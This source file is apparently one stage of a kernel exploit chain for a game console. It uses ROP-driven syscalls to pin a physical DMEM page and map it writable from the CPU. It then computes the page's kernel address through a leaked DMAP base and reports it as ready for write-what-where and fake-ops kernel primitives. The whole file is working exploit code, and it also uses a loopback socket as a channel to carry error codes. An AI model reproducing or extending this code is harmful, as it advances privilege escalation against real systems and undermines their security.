// Linchpin build, run 2/2: CPU-map a DMEM page at a PINNED physOffset, prove it's CPU-writable,
// and present the computed controlled-content kernel VA = DMAP_base + physOffset.
//
// The ROP model can't source mmap's offset from the alloc output buffer, so we PIN the phys with
// the search-range alloc variant 0xc0288001 and a tight window [S, S+len): the allocator must
// return exactly S (or fail), making S a build-time immediate usable as mmap's offset.
//   open dmem0 -> ioctl(0xc0288001, want phys S) -> mmap(0,len,R|W,SHARED,fd,S) -> fstat(fd,CPU_VA)
// fstat is a copyout writability test: RO page -> EFAULT (carrier reads it); writable -> stat
// struct lands (ret 0), read back via AAR. If writable, CPU_VA is a controlled-content page whose
// kernel alias is DMAP_base + S => THE LINCHPIN. DMAP_base this boot = 0xffffd89d00000000.
// Non-destructive. If console rebooted since dce_f12class, re-leak DMAP_base first. Lint: ./lint.sh.

const SYS_OPEN = 0x5;
const SYS_IOCTL = 0x36;
const SYS_MMAP = 0x1dd;
const SYS_FSTAT = 0xbd;
const SYS_SOCKET = 0x61;
const SYS_BIND = 0x68;
const SYS_SENDTO = 0x85;
const SYS_RECVFROM = 0x1d;
const DMEM_ALLOC_RANGE = 0xc0288001n; // with search range (pins phys)
// O_RDWR, O_NONBLOCK, AF_INET, SOCK_DGRAM are core.js globals.
const PORT = 0x3039;
const DMAP_BASE = 0xffffd89d00000000n; // this-boot value from dce_f12class.js
const WANT_PHYS = 0x2000430000n;       // run-1 no-range first-free (0x..400000 is system-reserved)
const ALLOC_LEN = 0x10000n;            // 64 KiB
const PROT_RW = 0x33;                  // R|W|GPU_R|GPU_W — DMEM apertures need GPU bits (finding1 maxprot gate)
// MAP_SHARED (0x1) is a core.js global — do not redeclare.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }
function errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '12': 'ENOMEM', '13': 'EACCES', '14': 'EFAULT', '22': 'EINVAL', '35': 'EAGAIN' };
  return m['' + n] || `errno=${n}`;
}

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const path = malloc(16);
  const nm = '/dev/dmem0';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  // alloc (range): +0 searchStart +8 searchEnd +0x10 len +0x18 align +0x20 memType
  const ab = malloc(0x28);
  for (let i = 0; i < 0x28; i += 8) write64(ab + i, 0n);
  write64(ab + 0x00, WANT_PHYS);                 // searchStart
  write64(ab + 0x08, WANT_PHYS + ALLOC_LEN);     // searchEnd (tight => phys == WANT_PHYS)
  write64(ab + 0x10, ALLOC_LEN);
  write64(ab + 0x18, ALLOC_LEN);                 // align
  write32(ab + 0x20, 0);                         // WB_ONION

  // destination for fstat writability test lives in the mmap'd page (CPU_VA from mmap rax)
  const statcap = malloc(0x100); // unused fallback; fstat writes into CPU_VA, not here

  // errno carrier
  const sa = malloc(16);
  for (let i = 0; i < 16; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, AF_INET);
  write8(sa + 2, (PORT >> 8) & 0xff); write8(sa + 3, PORT & 0xff);
  write8(sa + 4, 0x7f); write8(sa + 7, 0x01);
  const scratch = malloc(8); write32(scratch, 0x5a5a5a5a);

  const dopen = poc_syscall(SYS_OPEN, [path, O_RDWR | O_NONBLOCK, 0]);
  const alloc = poc_syscall(SYS_IOCTL, [0, DMEM_ALLOC_RANGE, ab]);
  const mm = poc_syscall(SYS_MMAP, [0, ALLOC_LEN, PROT_RW, MAP_SHARED, 0, WANT_PHYS]);
  const fst = poc_syscall(SYS_FSTAT, [0, 0]);
  dopen.forward = [{ to: alloc, arg: 0 }, { to: mm, arg: 4 }, { to: fst, arg: 0 }];
  mm.forward = [{ to: fst, arg: 1 }]; // CPU_VA -> fstat dst

  // carrier captures ALLOC's errno: open carrier socket+bind first, run alloc immediately
  // before errcall, then send/recv (which reuse the open socket). mmap/fstat run AFTER so
  // they can't clobber TLS errno before the snapshot. successful open/socket/bind don't set errno.
  const errcall = { address: native_context.targets.errno_fn, args: [] };
  const csock = poc_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]);
  const cbind = poc_syscall(SYS_BIND, [0, sa, 16]);
  const csend = poc_syscall(SYS_SENDTO, [0, 0, 4, 0, sa, 16]);
  const crecv = poc_syscall(SYS_RECVFROM, [0, scratch, 4, 0, 0, 0]);
  csock.forward = [{ to: cbind, arg: 0 }, { to: csend, arg: 0 }, { to: crecv, arg: 0 }];
  errcall.forward = [{ to: csend, arg: 1 }];

  // carrier now captures MMAP's errno: mm runs immediately before errcall; alloc/open before it
  // all succeed (no errno write). fstat runs last (uses mm's CPU_VA).
  // slots: 0 getpid,1 csock,2 cbind,3 dopen,4 alloc,5 mmap,6 errno_ptr,7 csend,8 crecv,9 fstat
  st = { dopen: 3, alloc: 4, mm: 5, fst: 9, csock: 1, cbind: 2, crecv: 8,
    ab_off: ab - backing, scratch_off: scratch - backing };
  return [csock, cbind, dopen, alloc, mm, errcall, csend, crecv, fst];
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }
function res64(i) { return stage_view.getBigUint64(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!st) { beacon('DMM', 'state missing'); flush_beacons(); return; }
  const dfd = res32(st.dopen), ar = res32(st.alloc), fr = res32(st.fst);
  const cpuva = res64(st.mm);
  const carrier_ok = res32(st.csock) >= 0 && res32(st.cbind) === 0 && res32(st.crecv) === 4;
  const errno_val = stage_view.getUint32(st.scratch_off, true) >>> 0;
  const P = stage_view.getBigUint64(st.ab_off, true);
  const mmFailed = cpuva > 0xffffffffffff0000n; // -errno sentinel
  const kva = DMAP_BASE + WANT_PHYS;

  beacon('DMM', `dmem_fd=${dfd} alloc_ret=${ar} phys=0x${P.toString(16)} mmap=0x${cpuva.toString(16)} fstat=${fr} errno=${carrier_ok ? errno_val + '(' + errname(errno_val) + ')' : 'CARRIER-FAIL'}`);
  flush_beacons();

  if (ar !== 0) { beacon('DMM', `VERDICT range-alloc failed (ret ${ar}, errno=${carrier_ok ? errname(errno_val) : '?'}) — ${errno_val === 12 ? 'ENOMEM: phys 0x' + WANT_PHYS.toString(16) + ' busy, pick another S.' : errno_val === 22 ? 'EINVAL: 0xc0288001 struct/ABI wrong, re-trace range-alloc.' : 'inspect.'}`); flush_beacons(); return; }
  if (mmFailed) { beacon('DMM', `VERDICT mmap failed (ret 0x${cpuva.toString(16)}, errno=${carrier_ok ? errname(errno_val) : '?'}) — ${errno_val === 22 ? 'EINVAL: prot/flags/offset rejected; try different prot or MAP flags.' : errno_val === 13 ? 'EACCES: maxprot forbids; GPU-only mapping.' : errno_val === 12 ? 'ENOMEM.' : 'inspect; DMEM CPU-map ABI.'}`); flush_beacons(); return; }

  if (fr === 0) {
    let head = '';
    try { const b = read_memory(cpuva, 32, 'DMM'); for (let i = 0; i < 16; i++) head += b[i].toString(16).padStart(2, '0'); } catch (e) { head = 'AAR-fail:' + (e && e.message); }
    beacon('DMM', `page CPU-WRITABLE (fstat wrote stat) head16=${head}`);
    beacon('DMM', `VERDICT LINCHPIN READY — controlled-content page at CPU 0x${cpuva.toString(16)} == kernel 0x${kva.toString(16)} (DMAP_base+phys). Aim F7 write-what-where / F6-β fake-ops here. VERIFY next: F7-write a marker to 0x${kva.toString(16)}, CPU-read it back.`);
  } else {
    beacon('DMM', `VERDICT mmap OK (CPU 0x${cpuva.toString(16)}) but fstat=${fr} (errno shown is alloc's=OK, not fstat's) — page likely CPU RO with prot 0x3; next run try prot=0x33 or GPU-write path. kernelVA would be 0x${kva.toString(16)}.`);
  }
  flush_beacons();
}
